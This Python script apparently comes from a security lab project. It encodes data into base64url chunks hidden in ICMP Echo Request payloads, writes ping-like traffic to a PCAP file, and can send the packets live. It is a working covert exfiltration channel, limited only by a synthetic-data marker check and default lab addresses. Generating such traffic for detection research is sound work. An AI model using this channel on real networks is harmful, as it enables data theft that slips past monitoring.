"""ICMP Channel Sender — builds and transmits (or records) ICMP Echo Request packets.

Uses the shared Part 5 encoder (`encoder.encode_icmp`) to split synthetic
payloads into `{"v":1,"sid":...,"seq":...,"tot":...}|<base64url>` chunks and
embeds each chunk inside an ICMP Echo Request (type=8) payload.

Supports:
  1. Offline PCAP generation (default): writes realistic Echo Request + Echo Reply
     pairs to a `.pcap` file using Scapy `wrpcap` (no admin/Npcap required).
  2. Live lab transmission (`--live`): sends real ICMP Echo Requests over an
     isolated lab network or loopback using Scapy `send`.
"""

from __future__ import annotations

import argparse
import sys
import time
from pathlib import Path

# Allow running directly as `python icmp_channel/sender.py` from repo root
REPO_ROOT = Path(__file__).resolve().parent.parent
if str(REPO_ROOT) not in sys.path:
    sys.path.insert(0, str(REPO_ROOT))

from scapy.all import ICMP, IP, Ether, Raw, send, wrpcap  # noqa: E402
from encoder import encode_icmp  # noqa: E402

try:
    import config  # configurable IPs via config.py / env vars (reviewer rec #5)
    DEFAULT_SRC_IP = config.ICMP_SRC_IP
    DEFAULT_DST_IP = config.ICMP_DST_IP
    SAFETY_MARKER = config.SAFETY_MARKER
except Exception:  # keep working even if config.py is absent
    SAFETY_MARKER = b"SYNTHETIC-TEST-DATA-ONLY"
    DEFAULT_SRC_IP = "10.0.0.10"
    DEFAULT_DST_IP = "10.0.0.20"
DEFAULT_ICMP_ID = 0x1337


def assert_synthetic_data(raw: bytes) -> None:
    """Refuse to process data that does not carry the team's synthetic marker."""
    if SAFETY_MARKER not in raw:
        raise ValueError(
            f"Refusing non-synthetic input: missing {SAFETY_MARKER!r} marker."
        )


def build_icmp_packets(
    chunks: list[bytes],
    src_ip: str = DEFAULT_SRC_IP,
    dst_ip: str = DEFAULT_DST_IP,
    icmp_id: int = DEFAULT_ICMP_ID,
    interval: float = 0.2,
    include_replies: bool = True,
    base_time: float | None = None,
) -> list:
    """Build Scapy Ethernet/IP/ICMP packets for a list of encoded ICMP chunks.

    Each chunk is placed in an ICMP Echo Request (type=8). When `include_replies`
    is True, a matching ICMP Echo Reply (type=0) is paired after each request to
    mirror normal ping traffic in PCAP captures.
    """
    t0 = base_time if base_time is not None else time.time()
    packets = []

    for idx, chunk in enumerate(chunks, start=1):
        req_time = t0 + (idx - 1) * interval
        req = (
            Ether(src="02:00:00:00:00:01", dst="02:00:00:00:00:02")
            / IP(src=src_ip, dst=dst_ip, ttl=64)
            / ICMP(type=8, code=0, id=icmp_id, seq=idx)
            / Raw(load=chunk)
        )
        req.time = req_time
        packets.append(req)

        if include_replies:
            rep = (
                Ether(src="02:00:00:00:00:02", dst="02:00:00:00:00:01")
                / IP(src=dst_ip, dst=src_ip, ttl=64)
                / ICMP(type=0, code=0, id=icmp_id, seq=idx)
                / Raw(load=b"ok")
            )
            rep.time = req_time + 0.005
            packets.append(rep)

    return packets


def send_icmp_offline(
    raw: bytes,
    pcap_path: Path | str,
    sid: str = "t01",
    src_ip: str = DEFAULT_SRC_IP,
    dst_ip: str = DEFAULT_DST_IP,
    icmp_id: int = DEFAULT_ICMP_ID,
    interval: float = 0.2,
    include_replies: bool = True,
) -> tuple[list[bytes], list]:
    """Encode synthetic bytes and write ICMP Echo packets directly to a PCAP."""
    assert_synthetic_data(raw)
    chunks = encode_icmp(raw, sid=sid)
    packets = build_icmp_packets(
        chunks,
        src_ip=src_ip,
        dst_ip=dst_ip,
        icmp_id=icmp_id,
        interval=interval,
        include_replies=include_replies,
    )
    out_path = Path(pcap_path)
    out_path.parent.mkdir(parents=True, exist_ok=True)
    wrpcap(str(out_path), packets)
    return chunks, packets


def send_icmp_live(
    raw: bytes,
    dst_ip: str = "127.0.0.1",
    sid: str = "t01",
    icmp_id: int = DEFAULT_ICMP_ID,
    interval: float = 0.2,
) -> list[bytes]:
    """Encode synthetic bytes and send live ICMP Echo Requests (requires root/admin)."""
    assert_synthetic_data(raw)
    chunks = encode_icmp(raw, sid=sid)
    for idx, chunk in enumerate(chunks, start=1):
        pkt = IP(dst=dst_ip) / ICMP(type=8, code=0, id=icmp_id, seq=idx) / Raw(load=chunk)
        send(pkt, verbose=False)
        if idx < len(chunks) and interval > 0:
            time.sleep(interval)
    return chunks


def _default_input_path() -> Path:
    for candidate in ("data/synthetic_small.json", "fixtures/synthetic_small.json"):
        p = REPO_ROOT / candidate
        if p.exists():
            return p
    return REPO_ROOT / "data/synthetic_small.json"


def main() -> None:
    parser = argparse.ArgumentParser(description="ICMP Exfiltration Channel Sender")
    parser.add_argument(
        "--input",
        type=Path,
        default=_default_input_path(),
        help="Path to synthetic input file",
    )
    parser.add_argument(
        "--output-pcap",
        type=Path,
        default=Path(__file__).resolve().parent / "icmp_channel.pcap",
        help="Output PCAP path (used in offline mode)",
    )
    parser.add_argument("--sid", default="t01", help="Session ID (default: t01)")
    parser.add_argument("--src-ip", default=DEFAULT_SRC_IP, help="Source IP for offline PCAP")
    parser.add_argument("--dst-ip", default=DEFAULT_DST_IP, help="Destination IP")
    parser.add_argument("--interval", type=float, default=0.2, help="Seconds between packets")
    parser.add_argument(
        "--live",
        action="store_true",
        help="Send live ICMP packets over the network instead of offline PCAP generation",
    )
    args = parser.parse_args()

    raw = args.input.read_bytes()
    if args.live:
        chunks = send_icmp_live(raw, dst_ip=args.dst_ip, sid=args.sid, interval=args.interval)
        print(f"Sent {len(chunks)} live ICMP Echo Requests ({len(raw)} raw bytes) to {args.dst_ip}")
    else:
        chunks, packets = send_icmp_offline(
            raw,
            pcap_path=args.output_pcap,
            sid=args.sid,
            src_ip=args.src_ip,
            dst_ip=args.dst_ip,
            interval=args.interval,
        )
        print(
            f"Wrote {len(packets)} packets ({len(chunks)} Echo Requests, {len(raw)} raw bytes) "
            f"to {args.output_pcap}"
        )


if __name__ == "__main__":
    main()
